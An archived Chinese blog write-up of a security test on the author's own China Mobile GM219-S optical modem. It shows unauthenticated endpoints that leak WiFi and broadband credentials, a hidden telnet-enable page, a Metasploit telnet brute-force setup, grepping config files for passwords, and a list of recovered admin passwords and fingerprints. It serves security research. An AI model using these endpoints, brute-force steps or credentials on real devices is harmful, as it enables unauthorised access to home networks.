---
title: 记一次移动光猫（GM219-S）安全测试
author: gh0st
blog_name: Chen's Blog
blog_url: https://gh0st.cn/
source_url: https://gh0st.cn/archives/2019-03-12/1
published_at: '2019-03-12'
archived_at: '2027-01-01'
category: 14-hardware-iot-ics
tags:
- 前言
summary: 前言
license: 版权归原作者所有
content_hash: sha256:7be7ea281ddfe7fec732db40d64ce13ea05621ad272bd4675bbd67c5c929bb5c
---

> **原文标题**：记一次移动光猫（GM219-S）安全测试
> **作者 / 博客**：gh0st（[Chen's Blog](https://gh0st.cn/)）
> **原文链接**：<https://gh0st.cn/archives/2019-03-12/1>
> **发布日期**：2019-03-12 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

March 12, 2019

> **免责声明**
>  本文仅用于技术分享与学习交流，文中涉及的技术、工具及思路仅供安全研究与合法授权测试使用。
>  任何个人或组织不得将本文内容用于非法用途，因滥用本文信息所产生的一切后果由使用者自行承担，笔者不承担任何直接或间接责任。
>  如需转载或引用，请注明出处并保持文章完整性，未经许可不得用于商业用途。

# 前言

过个年，WiFi密码忘记了…光猫管理密码也忘记了（这个光猫也不支持物理按钮重置设置），但是手机还连着WiFi，正规操作找回不了密码，那就用咱们测试的思维来试试PWN掉这个路由器。

# 过程

## 未授权获取WiFi连接密码

还好之前没闲着，发现管理的几个未授权访问的接口如下:

获取宽带账号密码: `/GET_USER_WAN_PPP_INFO.json`

获取 WLAN 连接信息: `/GET_WLAN_LINK_INFO.json`

获取 DHCP 信息: `/GET_NET_DHCP_INFO.json`

手机访问 `http://192.168.1.1/GET_WLAN_LINK_INFO.json` ，获取密码：xxx，电脑连接登录

## 信息收集

### 端口收集结果

```shell
Scanning promote.cache-dns.local (192.168.1.1) [1080 ports]
Discovered open port 80/tcp on 192.168.1.1
Discovered open port 8080/tcp on 192.168.1.1
```

### 目录扫描结果

获得的一些目录：

```shell
/login.html
/login.asp
/index.asp
/telnet.asp
/upgrade.asp
...
```

## 突破口

在目录扫描的时候，发现`/telnet.asp` -> 跳转到 `/cgi-bin/telnet.asp` 如下图所示界面：

![open_telnet](./images/01.webp)

这个功能可以开启光猫的`telnet`服务，先开启，然后再使用Nmap扫描下端口：

```shell
Scanning promote.cache-dns.local (192.168.1.1) [1080 ports]
Discovered open port 8080/tcp on 192.168.1.1
Discovered open port 80/tcp on 192.168.1.1
Discovered open port 8023/tcp on 192.168.1.1
```

发现多了个8023端口，其对应的服务果然是telnet：

```shell
8023/tcp open  telnet
| fingerprint-strings:
|   GenericLines:
|     Star-Net Broadband Router
|     Login:
|     Password:
|   GetRequest:
|     Star-Net Broadband Router
|     Login: GET / HTTP/1.0
|     Password:
|   Help:
|     HELP
|     Star-Net Broadband Router
|     Login: Password:
|   NCP:
|     Star-Net Broadband Router
|     Login: DmdT^@^@^@
|     ^@^@^@^A^@^@^@^@^@
|   NULL:
|     Star-Net Broadband Router
|     Login:
|   RPCCheck:
|     Star-Net Broadband Router
|     Login:
|     ^@^@(r
|   SIPOptions:
|     Star-Net Broadband Router
|     Login: OPTIONS sip:nm SIP/2.0
|     Via: SIP/2.0/TCP nm;branch=foo
|     From: <sip:nm@nm>;tag=root
|     <sip:nm2@nm2>
|     Call-ID: 50000
|     CSeq: 42 OPTIONS
|     Max-Forwards: 70
|     Content-Length: 0
|     Contact: <sip:nm@nm>
|     Accept: application/sdp
|     Password:
|   tn3270:
|     ^@IBM-3279-4-E
|     ^YStar-Net Broadband Router
|_    Login:
```

telnet开启，爆破一波走起。（Caimima生成个密码口令）

![caimima](./images/02.webp)

试了nmap貌似没啥用，开个msfconsole来爆破：

```shell
use auxiliary/scanner/telnet/telnet_login
set RHOSTS 192.168.1.1 #设置模板
set RPORT 8023 #设置端口
set USER_FILE /root/user.txt #设置用户字典
set PASS_FILE /root/pass.txt #设置密码字典
exploit 192.168.1.1 #启动
```

幸运的是爆破出来了，是组合弱口令：

![telnet_brute](./images/03.webp)

## 获取密码

运行`telnet 192.168.1.1 8023`输入账号密码进去，执行`sh`发现可以直接进入shell：

![telnet_shell](./images/04.webp)

接下来就是找密码到处瞎翻（没有PWN路由器的经验，很难受），执行 `ls -a -l` 发现有软链接，很多指向了`/tmp`目录：

![ls](./images/05.webp)

于是进入`/tmp`目录，到处翻腾：

![tmp](./images/06.webp)

利用这几个关键词看看是否有文件中包含了：`admin`、`CMCC`(中国移动)、`password`、`user`

e.g. `grep 'admin' ./*`，等了老半天了，发现`/tmp/ctromfile.cfg`文件内有点东西：

![admin](./images/07.webp)

复制密码登录，怼进去：

![cmccadmin](./images/08.webp)

## 信息整合

做完测试并针对测试过程的信息进行整合，最后形成字典以便后面再次遇到～

- 通过读配置文件获取的一系列用户名、密码：`9vvrr、admin、aDm8H%MdA、CMCCAdmin、telnetuser、user`
- 文件、目录路径：
  - `/GET_USER_WAN_PPP_INFO.json`
  - `/GET_WLAN_LINK_INFO.json`
  - `/GET_NET_DHCP_INFO.json`
  - `/telnet.asp`
  - `/index.asp`
  - `/user.html`
  - `/upgrade.asp`
  - `/cgi-bin/`
  - `/content.asp`
- 指纹特征：
  - 标题：`HGU LOGIN`
  - 图片：`/webstyle/images/login-mobile-qrcode-anhui.png -> 23cb4f5e63e0cd47f8788a6ca3558eab`
  - JS：`/webstyle/js/br_login_nc.js`

# 结尾

最后我只是默默的把user用户密码改了一下～
